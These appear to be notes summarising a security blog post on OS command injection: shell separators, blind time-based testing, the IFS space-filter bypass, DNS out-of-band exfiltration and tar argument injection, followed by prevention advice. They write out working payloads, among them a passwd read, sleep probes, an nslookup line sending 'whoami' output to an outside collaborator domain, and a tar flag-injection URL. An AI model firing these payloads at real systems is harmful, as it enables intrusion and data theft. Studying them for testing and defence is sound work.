# Vaadata - What is Command Injection? Exploitations and Security Best Practices (Yacine Djaber)
Source: https://www.vaadata.com/en/blog/what-is-command-injection-exploitations-and-security-best-practices/
Scraped: 2026-11-29

## Separators
Windows + Unix: `&`, `&&`, `|`, `||`. Unix-only: `;`, newline (`0x0a`/`\n`), backtick `` ` ``, `$()`.

## Classic (PHP dig example)
`shell_exec("dig ".$_POST['domain'])` -> `dig ;cat /etc/passwd` returns /etc/passwd.

## Blind
Server doesn't return output. Linux `sleep` / Windows `timeout` to suspend. Newsletter subscribe returning only a standard message -> `;sleep 5` -> server waits 5s = vulnerable.

## Filter bypass: IFS (no-space)
Server strips spaces. Use IFS (Internal Field Separator): `;sleep${IFS}5` keeps correct syntax while bypassing the space filter.

## Out-of-band (asynchronous execution)
When input is processed asynchronously, the command has no effect on the response -> sleep/time-based fails. Use OOB (SMTP/HTTP/DNS) to exfil to attacker server. DNS exfil via command substitution: output as a subdomain of attacker domain, trigger a DNS query:
`&nslookup $(whoami).<subdomain>.oastify.com&` -> attacker DNS sees `peter-hiHxI0`.

## Argument injection
When input is passed AS AN ARGUMENT (not concatenated) it looks safe, but manipulating arguments to a binary can give info disclosure -> RCE depending on the binary.
Example (tar archive app): code escapes each file with escapeshellarg then `tar cf my.tar <files>` -> but tar's `--use-compress-program` runs an external program:
`tar --use-compress-program='sleep 5 ' -cf /tmp/passwd /etc/passwd`.
Web payload: `/arg.php?file[]=x&file[]=--use-compress-program&file[]=sleep 5` -> 5s delay = vulnerable. (escapeshellarg does NOT stop argument injection - the values are valid single args, but they're malicious FLAGS.)

## Prevention
- Avoid system functions when a high-level API exists (mkdir() not system("mkdir")).
- If unavoidable: whitelist validation (alphanumeric only, no spaces).
- Argument injection fix: use `--` to end options so later args are operands: `touch -- $user_input`. For programs that don't support `--` (e.g. zip), prefix user paths with `./`.
